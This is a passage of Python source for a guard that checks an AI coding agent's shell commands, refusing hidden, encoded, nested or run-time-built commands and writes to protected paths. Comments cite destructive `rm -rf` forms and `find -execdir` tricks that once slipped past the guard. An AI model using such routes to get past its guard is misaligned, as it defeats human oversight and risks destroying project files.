    line sets plainly stands for its value (LineVariables) — in bash, unquoted, only if the value holds no space or
    glob, and quoted, as text; one the line names in any other way refuses the target. The working, temporary, home,
    settings and project folders are written out ($PWD is the folder the guard follows), with a `${NAME:-default}`
    meaning either. What is left built at run time is marked RUN_TIME for write_path_findings to judge.
    """
    alternatives: list[list[tuple[str, str | None]]] = []
    last = 0
    for match in TARGET_EXPANSION.finditer(raw):
        alternatives.append([(raw[last:match.start()], None)])
        quoted = match.group(0).startswith(DQ)
        options = expansion_values(match, raw, quoted, cwd, root, variable, powershell, order, inner or [])
        if isinstance(options, str):
            return Resolution([], [], options)
        alternatives.append(options)
        last = match.end()
    alternatives.append([(raw[last:], None)])
    count = 1
    for options in alternatives:
        count *= len(options)
    if count > MAX_VALUES:
        return Resolution([], [], "This writes to more paths than the guard reads (a variable holding many). "
                                  "Write the paths literally.")
    paths, dynamic = [], []
    for combination in itertools.product(*alternatives):
        text = "".join(piece for piece, _ in combination).replace(DQ, "")
        if not powershell and re.match(r"~[+-](/|$)", text):  # bash's `~+` is $PWD, `~-` is $OLDPWD
            if text[1] == "-":
                return Resolution([], [], BUILT_AT_RUN_TIME)
            text = str(cwd).replace("\\", "/") + text[2:]
        text = expand_home(text) if text.startswith("~") else text
        temporary = next((index for index, (_, kind) in enumerate(combination) if kind == TEMPORARY), None)
        if temporary is not None and ".." in re.split(r"[/\\]", unmark("".join(
                piece for piece, _ in combination[temporary + 1:]))):
            return Resolution([], [], TEMPORARY_PARENT)
        kinds = [kind for _, kind in combination if kind and kind != TEMPORARY]
        if kinds:
            dynamic.append((unmark(text), all(kind == "safe" for kind in kinds)))
        elif CMD_EXPANSION.search(text) or EXPANSION.search(text):
            dynamic.append((unmark(EXPANSION.sub(RUN_TIME, CMD_EXPANSION.sub(RUN_TIME, text))), False))
        else:
            paths.append(unmark(text))
    return Resolution(paths, dynamic)


def expansion_values(match: re.Match, raw: str, quoted: bool, cwd: str, root: str | None, variable: Variables | None,
                     powershell: bool, order: int, inner: list[str]) -> list[tuple[str, str | None]] | str:
    """What one expansion in a write target stands for: its values (each with None), RUN_TIME with "safe" (a number or
    a date) or "unsafe" (anything), or — a string — why the target is refused."""
    unknown, safe = [(RUN_TIME, "unsafe")], [(RUN_TIME, "safe")]
    if match.group("substitution") is not None:
        number = int(match.group("substitution"))
        body = inner[number] if number < len(inner) else ""
        if makes_temporary(body, variable):
            return [(temporary_path(), TEMPORARY)]
        return safe if SAFE_SUBSTITUTION.fullmatch(body.replace("'", "").replace('"', "")) else unknown
    if match.group("special") is not None:
        return safe if match.group("special") in SAFE_PARAMETERS else unknown
    environment = match.group("braced_env") or match.group("env") or match.group("cmd")
    if environment:
        folder = known_folder(environment, cwd, root)
        return [(folder, None)] if folder and not (variable and variable.sets_environment(environment)) else unknown
    name = match.group("braced") or match.group("plain")
    tail = match.group("tail") or ""
    default: list[tuple[str, str | None]] = []
    if tail:
        if not tail.startswith((":-", "-")):
            return BUILT_AT_RUN_TIME
        text = tail[2:] if tail.startswith(":-") else tail[1:]
        if built_at_run_time(text):
            return BUILT_AT_RUN_TIME
        default = [(text, None)]
    following = raw[match.end():match.end() + 1]
    # bash splits an unquoted expansion on IFS and globs each piece: one the line changes splits anything.
    splits = not powershell and not quoted
    if splits and variable is not None and variable.named("IFS"):
        return DISTRUSTED_VARIABLE
    if splits and any(not UNQUOTED_PLAIN.fullmatch(unmark(text)) for text, _ in default):
        return DISTRUSTED_VARIABLE
    line = variable(name, order) if variable else None
    if line is not None:
        if line.values is None or line.order >= order:
            return DISTRUSTED_VARIABLE
        if powershell and not quoted and following in (".", "["):
            return BUILT_AT_RUN_TIME  # a property or an element of what it holds, not the value itself
        values: list[tuple[str, str | None]] = []
        for value in line.values:
            if value == RUN_TIME:  # set from `$(date …)`: a number or a date
                values += safe
                continue
            text = unmark(value)
            if powershell:
                values += [(part, None) for part in value.split(",") if part]
                continue
            # Unquoted, bash splits a space and globs `*?[` and extglob's `@(…)`; a loop's own glob words are meant.
            if splits and (re.search(r"\s", text) if line.loop else not UNQUOTED_PLAIN.fullmatch(text)):
                return DISTRUSTED_VARIABLE
            values.append((value.translate(TEXT_GLOB) if quoted and not line.loop else value,
                           TEMPORARY if value == temporary_path() else None))
        return values + default
    folder = known_folder(name, cwd, root)
    if folder and not (variable and variable.sets_environment(name)) and \
            not (powershell and following in (".", "[") and not quoted):
        if splits and re.search(r"\s", folder):
            return DISTRUSTED_VARIABLE  # `rm -rf $HOME/x` with a space in the home folder's name removes two paths
        return [(folder, None)] + default
    if name.lower() in SAFE_VARIABLES and not powershell:
        return safe
    return unknown


def expanded_targets(raw: str, cwd: str, variable: Variables | None = None) -> list[str] | None:
    """The paths `raw` names once expanded, or None when any of it is built at run time or refused (git's and
    find's paths, which name what they act on whole)."""
    resolution = resolve_target(raw, cwd, variable=variable)
    return None if resolution.refusal or resolution.dynamic else resolution.paths


def temporary_folders() -> list[str]:
    folders = {tempfile.gettempdir(), os.environ.get("TMPDIR") or "", os.environ.get("TEMP") or "",
               os.environ.get("TMP") or "", "/tmp"}
    return [normal_path(folder).rstrip("/") for folder in folders if folder]


def run_time_findings(text: str, safe: bool, cwd: str, repo: Repo, whole: bool) -> list[Finding]:
    """
    A write target part of which is built when it runs. Under the temporary folder — when that folder is
    neither inside nor above the repository or Claude Code's settings — it is outside the repository whatever the rest is
    (`/tmp/$$.txt`, `"$TMPDIR/$name.log"`). Elsewhere only a name part made of a number or a date is read
    (`out-$(date +%s).txt`), as a wildcard no protected path can match; a whole name or folder built when it runs
    (`$(git ls-files)`, `$X/b`) is refused.
    """
    fixed, _, rest = text.partition(RUN_TIME)
    if ".." in re.split(r"[/\\]", rest.replace(RUN_TIME, "x")):
        return [hidden(BUILT_AT_RUN_TIME)]
    fixed_folder = fixed.rsplit("/", 1)[0] if "/" in fixed else ""
    if fixed_folder:
        absolute = normal_path(fixed_folder, cwd).rstrip("/")
        holds = [normal_path(repo.root).rstrip("/"),
                 normal_path(known_folder("claude_config_dir", cwd) or "~/.claude").rstrip("/")]
        if any(absolute == temp or absolute.startswith(temp + "/") for temp in temporary_folders()) \
                and not any(held == absolute or held.startswith(absolute + "/") or absolute.startswith(held + "/")
                            for held in holds):
            return []  # a temporary folder, neither inside the repository or the settings nor holding them
    folder, _, name = text.rpartition("/")
    if not safe or RUN_TIME in folder or not name.replace(RUN_TIME, ""):
        return [hidden(BUILT_AT_RUN_TIME)]
    pattern = text.replace(RUN_TIME, "*")
    rel = whole_target(pattern, cwd, repo.root)
    if rel is None:
        return claude_settings_findings(pattern, cwd, folder_too=True)
    return path_findings(rel, repo, whole_folder=True) if whole else glob_findings(rel, repo, unknown=True)


def write_path_findings(target: str, cwd: str, repo: Repo, whole: bool = False, raw: str | None = None,
                        variable: Variables | None = None, powershell: bool = False, order: int = 0,
                        inner: list[str] | None = None) -> list[Finding]:
    """
    What writing `target` — or, `whole`, removing or moving it with all it holds — reaches. `raw` is the
    same word with its LITERAL marks; a target built when it runs is judged on what it can name or refused
    (resolve_target, run_time_findings). PowerShell's `a,b` is two targets.
    """
    resolution = resolve_target(target if raw is None else raw, cwd, repo.root, variable, powershell, order, inner)
    if resolution.refusal:
        return [hidden(resolution.refusal)]
    paths = [part for path in resolution.paths for part in (path.split(",") if powershell else [path]) if part]
    findings = [finding for each in paths for finding in written_path_findings(each, cwd, repo, whole)]
    for text, safe in resolution.dynamic:
        findings += run_time_findings(text, safe, cwd, repo, whole)
    return findings


def written_path_findings(target: str, cwd: str, repo: Repo, whole: bool) -> list[Finding]:
    findings = git_config_file_findings(target, cwd)
    # A glob is kept as one, from the folder it starts in, so path_findings can judge what it matches.
    globbed = any(char in target for char in "*?[")
    rel = whole_target(target, cwd, repo.root) if whole or globbed else relative_to_root(target, cwd, repo.root)
    if rel:
        findings += path_findings(rel, repo, whole_folder=whole)
        if not isinstance(cwd, UnknownCwd):
            return findings
    return findings + claude_settings_findings(target, cwd, folder_too=True)


def change_dir(cwd: str, target: str, repo: Repo) -> str:
    """The folder `cd <target>` moves to from `cwd`: `~`, `$HOME`, `$env:USERPROFILE` and the like written
    out, and an UnknownCwd where the guard cannot name it — a variable, a substitution, `-`."""
    text = expand_known(target)
    if not text or text == "-" or text.startswith("~") or any(char in text for char in "$%`") \
            or SUBSTITUTION_WORD.search(text):
        return UnknownCwd(repo.root)
    native = to_native(text)
    if isinstance(cwd, UnknownCwd) and not os.path.isabs(native):
        return UnknownCwd(repo.root)
    return os.path.normpath(os.path.join(cwd, native))


PROJECT_HOOKS = frozenset({".githooks", "./.githooks"})
HOOKS_PATH_IN_ENV = re.compile(r"^(GIT_CONFIG_KEY_\d+=core\.hookspath|GIT_CONFIG_PARAMETERS=.*core\.hookspath)",
                               re.IGNORECASE)
POSIX_SHELLS = frozenset({"bash", "sh", "zsh", "dash", "ksh", "ash", "fish"})
POWERSHELL_HOSTS = frozenset({"pwsh", "powershell"})
# pwsh's and powershell's own options that take a value; `-Command`, `-File` and `-EncodedCommand` are read apart.
POWERSHELL_HOST_OPTIONS_WITH_VALUE = ("-executionpolicy", "-windowstyle", "-workingdirectory", "-configurationname",
                                      "-inputformat", "-outputformat", "-psconsolefile", "-settingsfile",
                                      "-custompipename", "-configurationfile", "-ep", "-ex", "-wd", "-if", "-of")
# `start /b x` and `start "" x` launch x (cmd's start, from bash): x is what is judged.
LAUNCHERS = frozenset({"start"})
# PowerShell's Start-Process: its program and its -ArgumentList are what runs.
START_PROCESS = frozenset({"start-process", "saps", "start"})
START_PROCESS_OPTIONS_WITH_VALUE = ("-filepath", "-argumentlist", "-workingdirectory", "-redirectstandardoutput",
                                    "-redirectstandarderror", "-redirectstandardinput", "-verb", "-windowstyle",
                                    "-credential", "-environment", "-path", "-pspath", "-args")
CMD_VARIABLE = re.compile(r"%[^%\s]+%|![^!\s]+!")
# A `$` the shell expands: a name, `${`, `$(`, or a special parameter — not a lone `$`.
EXPANSION = re.compile(r"\$[\w{(@*#?!$-]")
REDIRECT_WORD = re.compile(r"<<<|<<-|<<|<|>>|>|>&|<&|&>|&>>|>\||<>")
# Substitutions whose answer the guard knows: the checkout's own branch, and its own top folder.
CURRENT_BRANCH = re.compile(r"\s*git\s+(branch\s+--show-current|rev-parse\s+--abbrev-ref\s+HEAD|"
                            r"symbolic-ref\s+--short\s+HEAD)\s*")
SHOW_TOPLEVEL = re.compile(r"\s*git\s+rev-parse\s+--show-toplevel\s*")
# PowerShell that turns text into a script block and runs it.
SCRIPT_BLOCK_BUILDERS = re.compile(r"\[\s*(system\.management\.automation\.)?scriptblock\s*\]|invokescript|"
                                   r"newscriptblock", re.IGNORECASE)


def redirect_words(argv: list[str]) -> set[int]:
    """The positions in `argv` (past the command's name) of the shell's redirects — the operator, its file
    or descriptor, and a descriptor number before it (`2>&1`, `> out`, `<<EOF`): none is an argument."""
    dropped: set[int] = set()
    for index, word in enumerate(argv[1:], 1):
        following = argv[index + 1] if index + 1 < len(argv) else ""
        if (REDIRECT_WORD.fullmatch(word) or (word.isdigit() and REDIRECT_WORD.fullmatch(following))
                or (index > 1 and REDIRECT_WORD.fullmatch(argv[index - 1]))):
            dropped.add(index)
    return dropped


def pdftotext_prints(argv: list[str]) -> bool:
    """Whether pdftotext's last argument — redirects aside — is `-`, so it prints rather than writes a file."""
    dropped = redirect_words(argv)
    words = [argv[index] for index in range(1, len(argv)) if index not in dropped]
    return bool(words) and words[-1] == "-"


def nested_findings(argv: list[str], raw: list[str], cwd: str, repo: Repo, depth: int,
                    xargs_replaces: bool) -> list[Finding] | None:
    """
    What a shell started by this command runs — `bash -c '…'`, `pwsh -Command …`, `cmd /c …` — judged as
    if typed; None when the command starts no shell. A script built when it runs (a `$` the outer shell
    expands, `%VAR%`, a substitution, xargs' input) and a shell left to read its commands from its input
    (`… | bash`, `bash <<EOF`) are refused: the guard cannot see them.
    """
    name = program(argv[0])
    if name not in POSIX_SHELLS | POWERSHELL_HOSTS | {"cmd"}:
        return None
    # A redirect and its word are not the shell's arguments: `bash <<EOF` and `bash < x` read their input.
    dropped = redirect_words(argv)
    kept = [index for index in range(1, len(argv)) if index not in dropped]
    args, raw_args = [argv[index] for index in kept], [raw[index] for index in kept]
    stdin = [hidden(f"`{name}` reads its commands from its input.")]

    def judge(raw_text: str, powershell: bool, where: str = cwd, cmd: bool = False) -> list[Finding]:
        if not raw_text.strip():
            return stdin
        if "$" in raw_text or SUBSTITUTION_WORD.search(raw_text) or (cmd and CMD_VARIABLE.search(raw_text)) or (
                name == "fish" and "(" in raw_text):  # fish substitutes `(…)`
            return [hidden(f"`{name}` runs a script built when it runs.")]
        if xargs_replaces:
            return [hidden("xargs puts its input inside this script.")]
        return shell_findings(unmark(raw_text), where, repo, powershell, depth + 1)

    if name == "cmd":
        for index, arg in enumerate(args):
            if arg.lower() in ("/c", "/k", "/r"):
                text = " ".join(raw_args[index + 1:])
                if "'" in text or "^" in text:
                    return [hidden("cmd's own quoting (`^`, a `'` that is text to it) is not read by the guard.")]
                # Judged with PowerShell's tokenizing, which keeps Windows paths' backslashes as separators.
                return judge(text, True, cmd=True)
        return [] if "/?" in args else stdin
    if name in POSIX_SHELLS:
        index, command_string = 0, False
        texts: list[str] = []  # fish's `--command=…`, `--init-command …` and `-C …`
        while index < len(args):
            arg = args[index]
            if arg in ("--version", "--help"):
                return []
            if arg == "-" or (arg.startswith("-") and not arg.startswith("--") and "s" in arg[1:]):
                return stdin
            if arg == "--":
                index += 1
                break
            if arg.startswith("--"):
                option, equals, _ = arg.partition("=")
                if option in ("--command", "--init-command"):
                    texts.append(raw_args[index].partition("=")[2] if equals else
                                 raw_args[index + 1] if index + 1 < len(raw_args) else "")
                    index += 1 if equals else 2
                    continue
                index += 2 if arg in ("--rcfile", "--init-file") else 1
                continue
            if len(arg) > 1 and arg[0] in "-+":
                command_string = command_string or (arg[0] == "-" and "c" in arg[1:])
                if name == "fish" and arg[0] == "-" and "C" in arg[1:]:
                    texts.append(raw_args[index + 1] if index + 1 < len(raw_args) else "")
                    index += 2
                    continue
                index += 2 if arg[-1] in "oO" else 1
                continue
            break
        findings = [finding for text in texts for finding in judge(text, False)]
        if command_string:
            return findings + judge(raw_args[index] if index < len(raw_args) else "", False)
        if texts:
            return findings
        return [] if index < len(args) else stdin  # a script file runs; nothing else is read from the input
    if name in POWERSHELL_HOSTS:
        index, where = 0, cwd
        while index < len(args):
            arg = args[index]
            if not arg or arg[0] not in "-/":
                # Windows PowerShell runs a bare word as a command; pwsh runs it as a script file.
                return judge(" ".join(raw_args[index:]), True, where) if name == "powershell" else []
            option, _, attached = ("-" + arg[1:].lower()).partition(":")
            if len(option) >= 2 and "-command".startswith(option):
                rest = ([attached] if attached else []) + raw_args[index + 1:]
                return stdin if rest[:1] == ["-"] else judge(" ".join(rest), True, where)
            if len(option) >= 2 and "-file".startswith(option):
                return stdin if (args[index + 1:index + 2] or [attached or "-"]) == ["-"] else []
            if option in ("-e", "-ec") or (len(option) >= 3 and "-encodedcommand".startswith(option)):
                return []  # refused as an encoded command
            if option in ("-?", "-h", "-help") or (len(option) >= 2 and "-version".startswith(option)):
                return []
            if len(option) >= 2 and any(full.startswith(option) for full in POWERSHELL_HOST_OPTIONS_WITH_VALUE):
                value = attached or (args[index + 1] if index + 1 < len(args) else "")
                if option in ("-wd",) or (len(option) >= 3 and "-workingdirectory".startswith(option)):
                    where = change_dir(where, value, repo)
                index += 1 if attached else 2
                continue
            index += 1
        return stdin
    return None


def start_process_findings(argv: list[str], raw: list[str], cwd: str, repo: Repo, depth: int) -> list[Finding]:
    """PowerShell's `Start-Process <program> -ArgumentList …` runs the program with those arguments: they are
    judged as typed, or refused when built at run time."""
    values: dict[str, tuple[str, str]] = {}
    positional: list[tuple[str, str]] = []
    index = 1
    while index < len(argv):
        arg = argv[index]
        if arg.startswith("-") and len(arg) > 1:
            option, _, attached = arg.lower().partition(":")
            full = next((name for name in START_PROCESS_OPTIONS_WITH_VALUE if len(option) >= 2 and name.startswith(option)),
                        None)
            if full and attached:
                values[full] = (attached, attached)
                index += 1
            elif full:
                values[full] = (argv[index + 1], raw[index + 1]) if index + 1 < len(argv) else ("", "")
                index += 2
            else:
                index += 1
            continue
        positional.append((arg, raw[index]))
        index += 1
    file = values.get("-filepath") or values.get("-path") or values.get("-pspath") or (positional[:1] or [("", "")])[0]
    arguments = values.get("-argumentlist") or values.get("-args") or (positional[1:2] or [("", "")])[0]
    where = change_dir(cwd, values["-workingdirectory"][0], repo) if "-workingdirectory" in values else cwd
    findings = [finding for key in ("-redirectstandardoutput", "-redirectstandarderror") if key in values
                for finding in write_path_findings(values[key][0], where, repo)]
    raw_text = f"{file[1]} {arguments[1]}"
    if not file[0] or "$" in raw_text or SUBSTITUTION_WORD.search(raw_text) or arguments[0].startswith("@"):
        return findings + [hidden("Start-Process runs a program or arguments built when it runs.")]
    text = quoted(unmark(file[1])) + " " + unmark(arguments[1]).replace(",", " ")
    return findings + shell_findings(text, where, repo, True, depth + 1)


HOOKS_PATH_FINDING = Finding(
    "no-verify", DENY, "Never skip the git hooks. If a hook fails, fix what it found.", None)
GIT_ALIAS_FINDING = Finding(
    "hidden-command", DENY,
    "A git alias hides the command it runs from the guard. Run the git command itself.", None)
ALIAS_IN_ENV = re.compile(r"^(GIT_CONFIG_KEY_\d+=alias\.|GIT_CONFIG_PARAMETERS=.*alias\.)", re.IGNORECASE)

# Deeper than this, a command inside a command inside a command… is refused rather than judged.
MAX_NESTING = 5
EVALUATORS = frozenset({"eval"})
POWERSHELL_EVALUATORS = frozenset({"invoke-expression", "iex"})
# Programs that run text they are given: a found file's name handed to one is a command no one has read.
RUNS_TEXT = POSIX_SHELLS | POWERSHELL_HOSTS | EVALUATORS | POWERSHELL_EVALUATORS | {"cmd", "git", "xargs", "find",
                                                                                   "parallel"}


def hidden(reason: str) -> Finding:
    return Finding("hidden-command", DENY, f"{reason} The guard cannot see what it would run, so it refuses it.", None)


def unparsed(reason: str) -> Finding:
    """A command the guard could not read, as against one that hides what it runs: a person reads it."""
    return Finding("unparsed-command", ASK, f"{reason} The guard could not read it, so a person decides.", None)


def encoded_command(argv: list[str]) -> bool:
    """`pwsh -EncodedCommand <base64>` (or -enc, -e, -ec): a command no one can read before it runs. Every
    host option is read up to -Command or -File, past the values of options like -ExecutionPolicy."""
    if program(argv[0]) not in POWERSHELL_HOSTS:
        return False
    for arg in argv[1:]:
        if not arg or arg[0] not in "-/":
            continue  # a value, or a script: either way not the end of the host's own options
        option = ("-" + arg.lower()[1:]).partition(":")[0]
        if option in ("-e", "-ec") or (len(option) >= 3 and "-encodedcommand".startswith(option)):
            return True
        if len(option) >= 2 and ("-command".startswith(option) or "-file".startswith(option)):
            return False
    return False


def evaluated_findings(name: str, args: list[str], raw_args: list[str], cwd: str, repo: Repo, depth: int,
                       xargs_replaces: bool = False) -> list[Finding]:
    """`eval '<command>'` and `Invoke-Expression '<command>'` run their text: it is judged as typed. Text
    built at run time — a variable, a substitution, piped input — cannot be seen, so it is refused."""
    powershell = name in POWERSHELL_EVALUATORS
    kept = [raw_args[index] for index, arg in enumerate(args)
            if not (powershell and len(arg) >= 2 and "-command".startswith(arg.lower()))]
    text = " ".join(kept)
    if not text.strip() or "$" in text or SUBSTITUTION_WORD.search(text) or xargs_replaces:
        return [hidden(f"`{name}` runs text built when it runs.")]
    return shell_findings(unmark(text), cwd, repo, powershell, depth + 1)


# GNU parallel: its options that take a value, those that take its input from where the guard cannot read it, and
# the replacement strings it puts each input in (`{}`, `{.}`, `{/}`, `{1}`…).
PARALLEL_OPTIONS_WITH_VALUE = frozenset({"-j", "-P", "-S", "-n", "-N", "-L", "-d", "-C", "-E", "--jobs", "--sshlogin",
                                         "--max-args", "--delimiter", "--colsep", "--joblog", "--results", "--tmpdir",
                                         "--timeout", "--halt", "--env", "--workdir", "--wd"})
PARALLEL_UNREAD = frozenset({"-a", "--arg-file", "-I", "-i", "--replace", "--pipe", "--pipepart", "::::"})
PARALLEL_PLACE = re.compile(r"\{[^{}\s]*\}")
MAX_PARALLEL_INPUTS = 16


def parallel_findings(args: list[str], raw_args: list[str], cwd: str, repo: Repo, depth: int) -> list[Finding]:
    """`parallel <command> ::: <input>…` runs the command once per input, through a shell: each is judged as typed,
    with the input in its `{}` or after it. Input read from a file or a pipe, or a command built when it runs, is not
    seen (Book D154)."""
    index = 0
    while index < len(args) and args[index].startswith("-") and args[index] != ":::":
        if args[index] in PARALLEL_UNREAD or args[index].split("=", 1)[0] in PARALLEL_UNREAD:
            break
        index += 2 if args[index] in PARALLEL_OPTIONS_WITH_VALUE else 1
    if any(arg in PARALLEL_UNREAD or arg.split("=", 1)[0] in PARALLEL_UNREAD for arg in args) or ":::" not in args:
        return [unparsed("parallel takes the input it runs its command on from a file or a pipe, which the guard "
                         "does not read.")]
    until = args.index(":::")
    template = " ".join(raw_args[index:until])
    inputs = [word for word, plain in zip(raw_args[until:], args[until:]) if plain != ":::"]
    # Without a command, each input is a command line of its own.
    built = [template] if template.strip() else inputs
    if any("$" in text or SUBSTITUTION_WORD.search(text) for text in built):
        return [hidden("parallel runs a command built when it runs.")]
    template = unmark(template)
    findings: list[Finding] = []
    for value in [unmark(word) for word in inputs[:MAX_PARALLEL_INPUTS]]:
        word = quoted(value)
        text = value if not template.strip() else PARALLEL_PLACE.sub(lambda _: word, template) \
            if PARALLEL_PLACE.search(template) else f"{template} {word}"
        findings += shell_findings(text, cwd, repo, False, depth + 1)
    if len(inputs) > MAX_PARALLEL_INPUTS:
        findings.append(unparsed("parallel is given more inputs than the guard reads."))
    return findings


def make_reads_input(args: list[str]) -> bool:
    """`make -f -` (or `-f /dev/stdin`, `--file=-`): the makefile, and so every recipe, comes from the input."""
    for index, arg in enumerate(args):
        value = args[index + 1] if arg in ("-f", "--file", "--makefile") and index + 1 < len(args) else (
            arg.split("=", 1)[1] if arg.startswith(("--file=", "--makefile=")) else arg[2:] if arg.startswith("-f") else None)
        if value in ("-", "/dev/stdin"):
            return True
    return False


FIND_EXEC = frozenset({"-exec", "-execdir", "-ok", "-okdir"})
FIND_FILE_WRITERS = {"-fprint": 1, "-fprint0": 1, "-fls": 1, "-fprintf": 2}
# Expressions after which one -name no longer narrows what find reaches.
FIND_WIDENING = frozenset({"-o", "-or", ",", "!", "-not", "-path", "-ipath", "-wholename", "-iwholename", "-regex",
                           "-iregex"})


def tracked_matches(starts: list[str], names: list[str], cwd: str, repo: Repo) -> list[str]:
    """The tracked files under `starts` whose name is one of `names`, as absolute paths; none when a name is a glob,
    a start is outside the project, or git does not list them."""
    if not names or any(any(char in name for char in "*?[") for name in names):
        return []
    wanted = {name.lower() for name in names}
    found = []
    for start in starts:
        rel = whole_target(start, cwd, repo.root, pathspec=True)
        if rel is None:
            return []
        try:
            listed = repo._git("ls-files", "-z", "--", "." if rel in ("", ".") else rel)
        except GitUnavailable:
            return []
        if listed is None:
            return []
        found += [path for path in listed.split("\0") if path and path.rsplit("/", 1)[-1].lower() in wanted]
    return [posixpath.join(repo.root.replace("\\", "/"), path) for path in found]


def find_findings(args: list[str], raw_args: list[str], cwd: str, repo: Repo, depth: int) -> list[Finding]:
    """
    `find <folders> … -exec <command> {} ;` runs the command on what it finds, `-delete` removes it and
    `-fprint` writes a file. `{}` is judged as everything the search can reach — `<folder>/**/<name>`
    for one `-name`, else the folder whole — and a found name handed to a program that runs text is refused.
    """
    index = 0
    while index < len(args) and (args[index] in ("-H", "-L", "-P", "-D") or args[index].startswith("-O")):
        index += 2 if args[index] == "-D" else 1
    starts: list[str] = []
    findings: list[Finding] = []
    while index < len(args) and not args[index].startswith("-") and args[index] not in ("(", ")", "!", ","):
        # `find "$PWD/requirements" -delete` starts where $PWD is; `find "$X"` starts somewhere unknown.
        expanded = expanded_targets(raw_args[index], cwd)
        if expanded is None and any(word in FIND_EXEC or word in FIND_FILE_WRITERS or word == "-delete" for word in args):
            findings.append(hidden("find acts on what it finds from a folder built when it runs."))
        starts += expanded or []
        index += 1
    expression, raw_expression = args[index:], raw_args[index:]
    names = find_names(expression)
    reached = [f"{start.rstrip('/') or '/'}/**/{each}" for start in starts or ["."] for each in names] if names \
        else starts or ["."]
    position = 0
    while position < len(expression):
        word = expression[position]
        if word in FIND_FILE_WRITERS and position + 1 < len(expression):
            findings += write_path_findings(expression[position + 1], cwd, repo)
            position += 1 + FIND_FILE_WRITERS[word]
            continue
        if word == "-delete":
            # A plain name the project tracks is judged as the files it is, so the rule given is the one they meet
            # (`-name guard-config.json` is the guard's file, not a snapshot); a glob, or nothing tracked, as before.
            tracked = tracked_matches(starts or ["."], names, cwd, repo)
            findings += shell_findings("rm -rf " + " ".join(quoted(target) for target in tracked or reached), cwd, repo,
                                       False, depth + 1)
        elif word in FIND_EXEC:
            end = position + 1
            while end < len(expression) and raw_expression[end] not in (LITERAL[";"], ";", "+"):
                end += 1
            words = expression[position + 1:end]
            command = unwrap(words, raw_expression[position + 1:end], cwd, repo, False)
            if words and any("{}" in w for w in words) and command.argv and program(command.argv[0]) in RUNS_TEXT:
                findings.append(hidden("find hands the names it finds to a command that runs text."))
            elif word in ("-execdir", "-okdir") and command.argv and not judged_where_typed(command.argv):
                findings.append(hidden(EXECDIR_ELSEWHERE))
            elif any(".." in re.split(r"[/\\]", w.split("{}", 1)[1]) for w in words if "{}" in w):
                # `{}` is folded with the `..` after it, so `-exec rm -rf {}/../Migrations` climbed out of
                # `**/bin` to a root-level name.
                findings.append(hidden(FIND_CLIMBS))
            elif words:
                for target in reached:
                    text = " ".join(quoted(w.replace("{}", target)) for w in words)
                    findings += shell_findings(text, cwd, repo, False, depth + 1)
            position = end + 1
            continue
        position += 1
    return findings


def known_substitution(word: str, inner: list[str], pattern: re.Pattern) -> bool:
    """Whether `word` is a placeholder for a substitution whose command is `pattern` — whose answer the guard knows."""
    found = SUBSTITUTION_WORD.fullmatch(word.strip())
    return bool(found) and int(found.group(1)) < len(inner) and bool(pattern.fullmatch(inner[int(found.group(1))]))


# Writers that take what they write from a pipe when no path is named on them: PowerShell's cmdlets read a
# listed item's path from its input (`Get-ChildItem requirements | Remove-Item`), and xargs puts its input on the
# command line of whatever it runs (`ls requirements/fsd/* | xargs rm`).
PIPE_FED_CMDLETS = frozenset({"remove-item", "ri", "del", "erase", "rd", "rmdir", "rm", "move-item", "mi", "mv", "move",
                              "copy-item", "cpi", "cp", "copy", "rename-item", "rni", "ren", "set-content", "sc",
                              "add-content", "ac", "clear-content", "clc", "set-item", "si", "clear-item", "cli"})
# Commands a listing passes through on its way to a writer, its paths unchanged as far as the guard can tell.
PIPE_FILTERS = frozenset({"where-object", "where", "?", "select-object", "select", "sort-object", "sort", "grep", "head",
                          "tail", "uniq"})
# find's actions that print something other than the paths it finds, or nothing on its output:
# `-printf '%h'` prints the folder holding each, `-exec dirname {} ;` another command's output, `-ls` a long listing.
FIND_PRINT_CHANGERS = FIND_EXEC | frozenset(FIND_FILE_WRITERS) | frozenset({"-printf", "-ls"})
# Select-Object's options that pass the objects handed to it unchanged; the rest (`-ExpandProperty Parent`,
# `-Property`, a positional property) hand on something else.
SELECT_KEEPING = ("-first", "-last", "-skip", "-skiplast", "-index", "-unique", "-wait")
SELECT_KEEPING_WITH_VALUE = ("-first", "-last", "-skip", "-skiplast", "-index")
SELECT_CHANGING = ("-property", "-excludeproperty", "-expandproperty", "-inputobject", "-caseinsensitive")
# grep's options that print the matching lines whole; any other (`-o`, `-n`, `-c`, `-b`, `-H`) prints something else.
GREP_KEEPING_LETTERS = frozenset("vixwEFGPsqz")
GREP_KEEPING_LONG = frozenset({"--invert-match", "--ignore-case", "--word-regexp", "--line-regexp",
                               "--extended-regexp", "--fixed-strings", "--basic-regexp", "--perl-regexp",
                               "--no-messages", "--quiet", "--silent", "--null-data", "--regexp", "--file"})
XARGS_INSIDE_WORD = ("xargs puts each path it is handed inside a longer word here, so the writer acts on somewhere "
                     "else. Hand it the path whole (`rm -rf {}`), or name the paths on the command itself.")
FIND_CLIMBS = ("find hands each path it finds to a command that climbs out of it with `..`. Act on `{}` itself, or "
               "name the paths on the command itself.")
# `-execdir` and `-okdir` run their command in each found item's folder, while the guard judges it from the working
# one (`-execdir sh -c 'rm -rf ../Migrations'` and `-execdir git restore ../Migrations` passed). Only a
# reader, or a writer whose only path is `{}`, is judged as typed; anything else is refused.
EXECDIR_READERS = CONTENT_SEARCHERS | frozenset({"cat", "head", "tail", "less", "more", "wc", "file", "ls", "stat",
                                                 "du", "md5sum", "sha1sum", "sha256sum", "echo", "printf", "basename",
                                                 "dirname", "realpath", "readlink", "diff", "cmp"})
EXECDIR_WRITERS = WRITES_ALL_ARGS | WRITES_DESTINATION | CONTENT_WRITERS | IN_PLACE_EDITORS
EXECDIR_ELSEWHERE = ("-execdir runs its command in each folder it finds, not this one. Name the paths, or use "
                     "-exec.")


def judged_where_typed(argv: list[str]) -> bool:
    """Whether an `-execdir` command does the same in a found item's folder as in the working one: a reader that
    does not climb with `..`, or a writer handed nothing but `{}` and its options."""
    name = program(argv[0])
    if name in EXECDIR_READERS:
        return not any(re.search(r"(^|[/\\=])\.\.([/\\]|$)", arg) for arg in argv[1:])
    # An option holding a value (`--target-directory=../x`) is a path the guard would judge from the wrong folder.
    return name in EXECDIR_WRITERS and all(arg == "{}" or re.fullmatch(r"--?[A-Za-z][A-Za-z-]*", arg)
                                           for arg in argv[1:])


def changes_paths(name: str, args: list[str], powershell: bool) -> bool:
    """
    Whether a listing or a filter on its way to a writer hands on something other than the paths it lists or is
    handed: `-printf '%h'` or `Select-Object -ExpandProperty Parent` hands it the folders that hold them,
    which the guard would otherwise judge as the paths listed.
    """
    lowered = [arg.lower() for arg in args]
